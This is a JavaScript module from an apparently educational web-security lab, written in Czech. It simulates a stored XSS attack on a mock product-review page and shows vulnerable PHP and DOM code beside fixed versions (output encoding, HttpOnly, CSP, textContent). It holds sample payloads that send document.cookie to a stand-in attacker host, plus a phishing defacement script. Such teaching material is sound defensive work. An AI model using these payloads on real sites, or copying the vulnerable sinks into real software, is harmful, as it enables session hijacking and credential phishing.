/* ============================================================================
   vulns/xss.js — Stored XSS on a product-review page. Same interactive model as
   SQLi: realistic client page + "Síť" (client-side code) on the left, ONE
   cohesive copy-pastable recenze.php with per-section toggles on the right.
   Multiple payload types: cookie-stealer, benign, defacement/phishing, and an
   event-handler payload that needs no <script> tag.
   ========================================================================== */
(function (SL) {
  'use strict';
  var util = SL.util, el = util.el, S = SL.snippets.xss;

  var P_COOKIE = 'Skvělý produkt!\n<script>new Image().src="https://utocnik.cz/log?c="+document.cookie</script>';
  var P_BENIGN = 'Opravdu skvělá sluchátka, výdrž baterie výborná. Doporučuji!';
  var P_DEFACE = '<script>document.body.innerHTML=' +
    '"<div style=\'padding:24px\'><h2>Účet byl dočasně zablokován</h2>' +
    '<p>Pro obnovení zadejte heslo:</p><input type=password><button>Ověřit</button></div>"</script>';
  var P_IMG = '<img src=x onerror="new Image().src=\'https://utocnik.cz/log?c=\'+document.cookie">';

  var CLIENT_JS_UNSAFE =
"// vykresleni ulozene recenze v prohlizeci navstevnika\n" +
"const box = document.getElementById('review');\n" +
"// NEBEZPECNE sinky — obsah se interpretuje jako HTML / kod:\n" +
"box.innerHTML = data.body;              // spusti napr. <img onerror=...>\n" +
"document.write(data.body);              // rekonstruuje dokument vc. <script>\n" +
"eval('renderStars(' + data.body + ')'); // vykona retezec jako JavaScript";

  var CLIENT_JS_SAFE =
"// vykresleni ulozene recenze v prohlizeci navstevnika\n" +
"const box = document.getElementById('review');\n" +
"// BEZPECNE — textContent vlozi obsah jako PROSTY TEXT:\n" +
"box.textContent = data.body;\n" +
"// zadny <script>, <img onerror> ani jina znacka se timto nespusti";

  function fixTitle(id) {
    if (id === 'safeDom') return 'Bezpečné DOM API (textContent)';
    var f = SL.content.xss.fixes.filter(function (x) { return x.id === id; })[0];
    return f ? f.title : id;
  }
  function detectType(p) {
    if (!/[<>]|on\w+\s*=/.test(p)) return 'benign';
    return /document\.cookie/.test(p) ? 'cookie' : 'deface';
  }

  /* ---- request model (single source of truth) -------------------------- */
  function buildRequest(ctx) {
    var c = ctx.comment != null ? ctx.comment : P_COOKIE;
    return {
      method: 'POST', scheme: 'https', host: 'eshop-priklad.cz', path: '/recenze.php',
      contentType: 'application/x-www-form-urlencoded',
      query: [],
      body: [
        { name: 'produkt_id', value: '847' },
        { name: 'comment', value: c, tainted: detectType(c) !== 'benign' }
      ],
      headers: [
        { name: 'Host', value: 'eshop-priklad.cz' },
        { name: 'Content-Type', value: 'application/x-www-form-urlencoded' },
        { name: 'Origin', value: 'https://eshop-priklad.cz' },
        { name: 'Cookie', value: 'PHPSESSID=utocnik-2af19c (relace útočníka)', dim: true }
      ],
      cookie: { value: 'PHPSESSID=utocnik-2af19c', attached: true }
    };
  }

  /* ---- scenario: realistic product / review page ----------------------- */
  function buildScenario(host, api) {
    var ta = el('textarea', { id: 'xss-comment', spellcheck: 'false' });
    ta.value = P_COOKIE;
    var clientDomApi = 'unsafe'; // how the client inserts the review into the DOM
    function ctx() { return { comment: ta.value, type: detectType(ta.value), clientDomApi: clientDomApi }; }

    function chip(label, val) {
      return el('button', { class: 'payload-chip', type: 'button',
        onClick: function () { ta.value = val; ta.focus(); },
        html: util.icon('bolt') + util.escapeHtml(label) });
    }
    function benignChip(label, val) {
      return el('button', { class: 'payload-chip legit', type: 'button',
        onClick: function () { ta.value = val; ta.focus(); },
        html: util.icon('check') + util.escapeHtml(label) });
    }

    var existing = SL.db.state.reviews.map(function (r) {
      return el('div', { class: 'web-review' }, [
        el('div', { class: 'ra', html: util.escapeHtml(r.author) + ' &nbsp;<span class="web-stars">' + '★'.repeat(r.stars) + '</span>' }),
        el('div', { class: 'rb', text: r.body })
      ]);
    });

    var page = el('div', { class: 'webpage', style: '--w-brand:#e0457b' }, [
      el('div', { class: 'web-nav' }, [
        el('div', { class: 'web-logo', html: '<span class="lm">' + util.icon('flask') + '</span>NákupShop' }),
        el('div', { class: 'web-links' }, [el('span', { text: 'Katalog' }), el('span', { text: 'Akce' }), el('span', { text: 'Košík' })]),
        el('div', { class: 'spacer' }),
        el('div', { class: 'web-acc', html: '<span class="web-avatar">U</span>Účet' })
      ]),
      el('div', { class: 'web-main' }, [
        el('div', { class: 'web-card' }, [
          el('div', { class: 'web-product' }, [
            el('div', { class: 'web-thumb', html: util.icon('packet') }),
            el('div', {}, [
              el('div', { class: 'web-h', text: 'Bezdrátová sluchátka AeroSound Pro' }),
              el('div', { class: 'web-stars', html: '★★★★☆ <span class="web-muted">(128 hodnocení)</span>' }),
              el('div', { class: 'web-price', text: '2 499 Kč', style: 'margin-top:8px' })
            ])
          ]),
          el('div', { class: 'web-reviews' }, [
            el('div', { class: 'web-muted', style: 'margin-bottom:4px', text: 'Recenze zákazníků' })
          ].concat(existing))
        ]),
        el('div', { class: 'web-card' }, [
          el('h3', { class: 'web-h', style: 'font-size:15px', text: 'Napsat recenzi' }),
          el('div', { class: 'web-field' }, [el('label', { text: 'Vaše hodnocení' }), ta]),
          el('div', { class: 'payload-row' }, [
            el('span', { class: 'payload-label', text: 'Útočné payloady:' }),
            chip('krádež cookie', P_COOKIE),
            chip('bez <script> (onerror)', P_IMG),
            chip('defacement / phishing', P_DEFACE)
          ]),
          el('div', { class: 'payload-row' }, [
            el('span', { class: 'payload-label', text: 'Neškodná recenze:' }),
            benignChip('běžný text', P_BENIGN)
          ]),
          el('button', { class: 'web-btn', type: 'button',
            onClick: function () { api.attack(ctx()); },
            html: util.icon('bug') + 'Odeslat recenzi a zobrazit jako administrátor' }),
          el('div', { class: 'web-hint', style: 'margin-top:10px',
            text: 'Tip: klientské vykreslení a stav cookie najdete v záložce „Síť" tohoto prohlížeče.' }),
          api.resultEl
        ])
      ])
    ]);

    // Client-side code + the victim browser's cookie state live in the "Síť" view.
    // The DOM-API toggle (safe textContent ↔ unsafe innerHTML/document.write/eval)
    // is a CLIENT-side control, like SQLi's JavaScript toggle.
    function clientExtra() {
      var httponly = api.fixesApplied().indexOf('httponly') !== -1;
      var cookieRow = el('div', { class: 'dt-row', html: '<span class="dt-k">document.cookie</span>' +
        (httponly
          ? '<span class="dt-v dim">"" — session skryta (HttpOnly)</span>'
          : '<span class="dt-v taint">' + util.escapeHtml(SL.db.state.session.cookie) + '</span>') });

      var codeHost = el('div');
      function renderDomCode() {
        var unsafe = clientDomApi === 'unsafe';
        util.clear(codeHost);
        codeHost.appendChild(util.renderCode({ lang: 'js',
          title: unsafe ? 'NEBEZPEČNÉ sinky (innerHTML / document.write / eval)' : 'BEZPEČNÉ (textContent)',
          code: unsafe ? CLIENT_JS_UNSAFE : CLIENT_JS_SAFE }));
      }
      var domInput = el('input', { type: 'checkbox', checked: clientDomApi === 'safe', 'aria-label': 'DOM API' });
      var state = el('span', { class: 'dt-tg-state ' + (clientDomApi === 'safe' ? 'on' : 'off'),
        text: clientDomApi === 'safe' ? 'BEZPEČNÉ' : 'NEBEZPEČNÉ' });
      domInput.addEventListener('change', function () {
        clientDomApi = domInput.checked ? 'safe' : 'unsafe';
        state.className = 'dt-tg-state ' + (domInput.checked ? 'on' : 'off');
        state.textContent = domInput.checked ? 'BEZPEČNÉ' : 'NEBEZPEČNÉ';
        renderDomCode();
      });
      var tg = el('div', { class: 'dt-toggle' }, [
        el('div', { class: 'dt-tg-text', html: '<b>DOM API</b> — jak klient vloží recenzi do stránky' }),
        state,
        el('label', { class: 'switch' }, [domInput, el('span', { class: 'track' }), el('span', { class: 'thumb' })])
      ]);
      renderDomCode();

      return el('div', { class: 'dt-sec' }, [
        el('h5', { text: 'Prohlížeč oběti (administrátora)' }),
        el('div', { class: 'dt-note', html: 'Zda je session cookie čitelná z JS, určuje příznak ' +
          '<strong>HttpOnly</strong> (server). Jak se recenze vloží do stránky, určuje <strong>DOM API</strong> (klient):' }),
        cookieRow,
        tg,
        codeHost
      ]);
    }

    return util.simBrowser({
      url: '<span class="ed">eshop-priklad.cz</span>/produkt/847',
      page: page,
      requestModel: function () { return buildRequest(ctx()); },
      onAttack: function () { api.attack(ctx()); },
      clientExtra: clientExtra
    });
  }

  /* ---- the COHESIVE, copy-pastable server file (recenze.php) ------------ */
  function serverFile(applied) {
    return {
      lang: 'php', filename: 'recenze.php',
      parts: [
        { fixed: ['<?php', '// recenze.php — ulozeni a vypis recenzi produktu', ''] },
        { fixed: ['// 1) Bezpecnostni HTTP hlavicky'] },
        { id: 'csp', name: 'Content Security Policy',
          vulnLines: [
            "// Zadna CSP — prohlizec spusti libovolny inline <script>",
            "// header(\"Content-Security-Policy: ...\");"],
          secureLines: [
            "// CSP: jen skripty z vlastni domeny, zadny inline JS",
            "header(\"Content-Security-Policy: default-src 'self'; script-src 'self'\");"] },
        { fixed: ['', '// 2) Session cookie'] },
        { id: 'httponly', name: 'Session cookie',
          vulnLines: [
            "session_set_cookie_params(['httponly' => false]);  // citelna z JS",
            "session_start();"],
          secureLines: [
            "session_set_cookie_params(['httponly' => true, 'secure' => true]);",
            "session_start();"] },
        { fixed: ['', '// 3) Ulozeni recenze z formulare'] },
        { id: 'sanitize', name: 'Ošetření vstupu',
          vulnLines: [
            "$comment = $_POST['comment'] ?? '';   // ulozi se presne, co prislo"],
          secureLines: [
            "$comment = $_POST['comment'] ?? '';",
            "$comment = strip_tags($comment);         // pryc s HTML znackami",
            "if (mb_strlen($comment) > 500) { http_response_code(400); exit; }"] },
        { fixed: [
          "$pdo->prepare('INSERT INTO reviews (body) VALUES (?)')->execute([$comment]);",
          '',
          '// 4) Vypis vsech recenzi na strance',
          "$reviews = $pdo->query('SELECT body FROM reviews')->fetchAll();"] },
        { id: 'encode', name: 'Output Encoding (kontextové escapování)',
          vulnLines: [
            "foreach ($reviews as $r) {",
            "    // Vstup vlozen primo do HTML — pripadny <script> se SPUSTI",
            "    echo '<div class=\"review\">' . $r['body'] . '</div>';",
            "}"],
          secureLines: [
            "foreach ($reviews as $r) {",
            "    // htmlspecialchars zobrazi obsah jako TEXT, nikdy jako kod",
            "    $safe = htmlspecialchars($r['body'], ENT_QUOTES, 'UTF-8');",
            "    echo '<div class=\"review\">' . $safe . '</div>';",
            "}"] },
        { fixed: ['?>'] }
      ]
    };
  }

  /* ---- buildFlow: 5 stages, multiple payload types --------------------- */
  function buildFlow(applied, ctx) {
    ctx = ctx || {};
    var res = SL.backend.xssReview(ctx, applied);
    var type = res.type, nf = res.neutralizingFix;
    // pdRaw = raw truncated payload (for textContent / segment rendering);
    // pd = HTML-escaped version (only for `{ html: ... }` contexts).
    var pdRaw = res.payload.length > 96 ? res.payload.slice(0, 94) + '…' : res.payload;
    var pd = util.escapeHtml(pdRaw);
    var goal = type === 'cookie' ? 'přečíst <code>document.cookie</code> a odeslat session token útočníkovi'
      : type === 'deface' ? 'podvrhnout obsah stránky (defacement / phishing formulář)'
      : '';
    var steps = [];
    var benign = type === 'benign';

    // Stage 0 — KLIENT
    steps.push({
      stage: 0, dataLabel: benign ? 'Text recenze' : 'Obsah recenze odeslané útočníkem',
      data: benign ? [{ t: res.payload }] : [{ t: pdRaw, taint: true }],
      note: benign
        ? 'Zákazník napíše běžnou textovou recenzi — žádný kód, žádný útok.'
        : 'Útočník místo hodnocení vloží do recenze kód, jehož cílem je ' + goal + '.',
      noteState: benign ? 'neutral' : 'danger', flaw: benign ? null : 'directOutput'
    });

    // Stage 1 — HTTP POŽADAVEK
    steps.push({
      stage: 1, dataLabel: 'HTTP požadavek odeslaný na server',
      data: { html: util.flowRequestHtml(buildRequest({ comment: res.payload })) },
      note: benign
        ? 'Recenze putuje na server jako parametr <code>comment</code>.'
        : 'Payload putuje na server jako běžná recenze (<code>comment</code>). Jde o <strong>Stored XSS</strong> — ' +
          'uloží se a spustí později v prohlížeči každého, kdo si stránku zobrazí.',
      noteState: benign ? 'neutral' : 'danger', flaw: benign ? null : 'directOutput'
    });

    // Stage 2 — BACKEND (input handling)
    if (res.sanitize) {
      steps.push({
        stage: 2, dataLabel: 'Ošetření vstupu (strip_tags)',
        data: { html: benign ? 'Text bez značek &rarr; beze změny' :
          '<span class="taint">' + pd + '</span> &rarr; <strong>značky odstraněny</strong> &rarr; zůstane jen text' },
        code: Object.assign({ title: 'recenze.php — sanitizace', safe: true, hl: [2, 3] }, S.inputSanitize),
        note: 'Sanitizace na vstupu odstraní veškeré HTML značky i on*=handlery. Do databáze se uloží pouze ' +
          'neškodný text — spustitelný kód je pryč.',
        noteState: 'safe', fix: 'sanitize', fixLabel: fixTitle('sanitize')
      });
    } else {
      steps.push({
        stage: 2, dataLabel: 'Zpracování na serveru',
        data: { html: benign ? 'Recenze uložena beze změny.' :
          'Recenze uložena <strong>beze změny</strong>, včetně <span class="taint">' + pd + '</span>.' },
        note: benign ? 'Backend recenzi uloží tak, jak přišla.' :
          'Backend recenzi uloží bez sanitizace. Nebezpečí se „uspí" v databázi a probudí se až při zobrazení.',
        noteState: benign ? 'neutral' : 'danger', flaw: benign ? null : 'directOutput'
      });
    }

    // Stage 3 — DATABÁZE
    steps.push({
      stage: 3, dataLabel: 'Záznam v tabulce reviews',
      data: { html: (res.sanitize || benign)
        ? "INSERT … body = <strong>" + util.escapeHtml((res.sanitize ? res.stored : res.payload).slice(0, 60)) + "</strong>"
        : "INSERT … body = <span class=\"taint\">" + pd + "</span>" },
      dataSafe: res.sanitize || benign,
      note: (res.sanitize || benign)
        ? 'V databázi je jen neškodný text — nic, co by se mohlo spustit.'
        : 'Škodlivý kód je nyní <strong>trvale uložen</strong>. Persistence je důvod, proč je Stored XSS ' +
          'závažnější než reflektovaný.',
      noteState: (res.sanitize || benign) ? 'safe' : 'danger',
      flaw: (res.sanitize || benign) ? null : 'directOutput',
      fix: res.sanitize ? 'sanitize' : null, fixLabel: res.sanitize ? fixTitle('sanitize') : null
    });

    // Stage 4 — ODPOVĚĎ (admin opens the page → browser renders)
    var outcome;
    if (benign) {
      steps.push({ stage: 4, dataLabel: 'Prohlížeč administrátora vykresluje recenzi',
        data: { html: 'Zobrazeno: <strong>' + util.escapeHtml(res.payload) + '</strong>' },
        note: 'Recenze se zobrazí jako obyčejný text — nic se nespouští. Takto vypadá normální provoz.',
        noteState: 'neutral', blocked: true });
      outcome = { state: 'neutral', html: '<div class="sr-title">' + util.icon('check') + 'Recenze zobrazena</div>' +
        'Neškodná recenze se zobrazila jako text — žádný útok, normální provoz aplikace.' };
    } else if (!res.executes) {
      // blocked by encode / sanitize / csp (server) or safe DOM API (client)
      var blk = nf === 'encode'
        ? { data: 'Uložený kód <span class="taint">&lt;script&gt;…&lt;/script&gt;</span> &rarr; vypsán jako ' +
              '<strong>text</strong>: <code>&amp;lt;script&amp;gt;…&amp;lt;/script&amp;gt;</code>',
            snip: S.outputEncoding, hl: [3, 7],
            note: 'Payload doputoval nebezpečný až sem (i v databázi je uložen jako spustitelný kód). Až <strong>při ' +
              'výpisu</strong> ho kontextové escapování (htmlspecialchars) převede na entity — zobrazí se jako neškodný ' +
              'text a prohlížeč jej nevykoná. Toto je primární obrana.' }
        : nf === 'sanitize'
        ? { data: 'Uložen jen text — v HTML není žádný spustitelný kód', snip: S.inputSanitize, hl: [2, 3],
            note: '<strong>Útok zablokován už na vstupu.</strong> Na rozdíl od ostatních vrstev tu kód vůbec nedoputuje ' +
              'do databáze — strip_tags ho odstraní hned při ukládání, takže není co vykonat.' }
        : nf === 'csp'
        ? { data: 'Uložený <span class="taint">&lt;script&gt;</span> je v HTML &rarr; CSP: ' +
              '<strong>Refused to execute inline script</strong> (script-src \'self\')',
            snip: S.csp, hl: [5],
            note: 'Payload je nebezpečný celou cestou — je <strong>i nebezpečně uložen v databázi</strong> a doputuje ' +
              'až do prohlížeče administrátora (i nebezpečné DOM API by ho vložilo do stránky). Až <strong>na poslední ' +
              'úrovni</strong> Content Security Policy zakáže spuštění inline skriptů i on*=handlerů — prohlížeč jej odmítne.' }
        : { client: true, lang: 'js', code: CLIENT_JS_SAFE,
            data: 'Uložený kód doputuje do prohlížeče, ale klient ho vloží přes <code>textContent</code> &rarr; ' +
              '<strong>prostý text</strong>',
            note: 'Payload je nebezpečný celou cestou (i uložený v databázi), ale až <strong>při vykreslení</strong> ho ' +
              'bezpečné DOM API (<code>textContent</code>) vloží jako text — žádný <code>&lt;script&gt;</code>, ' +
              '<code>&lt;img onerror&gt;</code> ani jiný kód se nespustí. Řeší i DOM-based XSS.' };
      var codeObj = blk.client
        ? { lang: 'js', title: 'klient — bezpečné DOM API', code: blk.code, safe: true }
        : Object.assign({ title: 'recenze.php — ' + fixTitle(nf), safe: true, hl: blk.hl }, blk.snip);
      steps.push({ stage: 4, dataLabel: 'Prohlížeč administrátora vykresluje recenzi',
        data: { html: blk.data }, code: codeObj,
        note: blk.note, noteState: 'safe', fix: nf, fixLabel: fixTitle(nf), blocked: true });
      outcome = { state: 'safe', html: '<div class="sr-title">' + util.icon('shield') + 'Útok zablokován</div>' +
        'Kód se nespustil. Aktivní opatření: <code>' + util.escapeHtml(fixTitle(nf)) + '</code>.' };
    } else if (type === 'cookie' && res.cookieReadable) {
      steps.push({ stage: 4, dataLabel: 'Prohlížeč administrátora — skript se spustil',
        data: { html: 'new Image().src="utocnik.cz/log?c=" + <span class="taint">' + util.escapeHtml(res.adminCookie) + '</span>' },
        code: Object.assign({ title: 'recenze.php — zranitelné', hl: [3] }, S.directOutput),
        note: '<strong>Útok uspěl.</strong> Prohlížeč administrátora spustí uložený kód a tiše odešle jeho ' +
          'session cookie útočníkovi, který tak převezme administrátorský účet.',
        noteState: 'danger', flaw: 'noHttpOnly', blocked: false });
      outcome = { state: 'danger', html: '<div class="sr-title">' + util.icon('alert') + 'Session cookie odcizena</div>' +
        'Kód se spustil v prohlížeči administrátora a odeslal <code>' + util.escapeHtml(res.adminCookie) + '</code> na <code>utocnik.cz</code>.' };
    } else if (type === 'cookie') {
      // executes but HttpOnly hid the cookie
      steps.push({ stage: 4, dataLabel: 'Prohlížeč administrátora — skript se spustil',
        data: { html: 'Skript běží, ale <code>document.cookie</code> &rarr; <strong>"" (HttpOnly)</strong>' },
        code: Object.assign({ title: 'session cookie — HttpOnly', safe: true, hl: [1] }, S.httpOnly),
        note: '<strong>Cookie ochráněna</strong> příznakem HttpOnly — skript ji nepřečte. <strong>XSS se ale ' +
          'přesto spustil!</strong> HttpOnly řeší jen krádež cookie, ne XSS jako takové: útočník může měnit ' +
          'stránku, odesílat požadavky za oběť nebo číst data z DOM. Primární obranou je output encoding.',
        noteState: 'warn', fix: 'httponly', fixLabel: fixTitle('httponly'), blocked: false });
      outcome = { state: 'warn', html: '<div class="sr-title">' + util.icon('alert') + 'Cookie chráněna, ale XSS běží</div>' +
        'HttpOnly zabránil krádeži cookie, ale skript se <strong>přesto spustil</strong>. Přidejte output encoding — HttpOnly XSS neřeší.' };
    } else {
      // deface / phishing — executes regardless of HttpOnly
      steps.push({ stage: 4, dataLabel: 'Prohlížeč administrátora — skript se spustil',
        data: { html: 'document.body.innerHTML = <span class="taint">"&lt;falešný přihlašovací formulář&gt;"</span>' },
        code: Object.assign({ title: 'recenze.php — zranitelné', hl: [3] }, S.directOutput),
        note: '<strong>Útok uspěl.</strong> Skript přepsal obsah stránky falešným formulářem (phishing). ' +
          'Nepotřebuje cookie — <strong>HttpOnly by tady vůbec nepomohl</strong>. Zastaví ho jedině output ' +
          'encoding, sanitizace nebo CSP.',
        noteState: 'danger', flaw: 'directOutput', blocked: false });
      outcome = { state: 'danger', html: '<div class="sr-title">' + util.icon('alert') + 'Stránka podvržena (phishing)</div>' +
        'Skript přepsal obsah stránky falešným přihlašovacím formulářem. HttpOnly proti tomuto typu XSS nepomáhá.' };
    }

    return { steps: steps, outcome: outcome };
  }

  SL.composeVuln('xss', { index: 2, buildRequest: buildRequest, serverFile: serverFile,
    scenario: { build: buildScenario }, buildFlow: buildFlow });
})(SecurityLab);
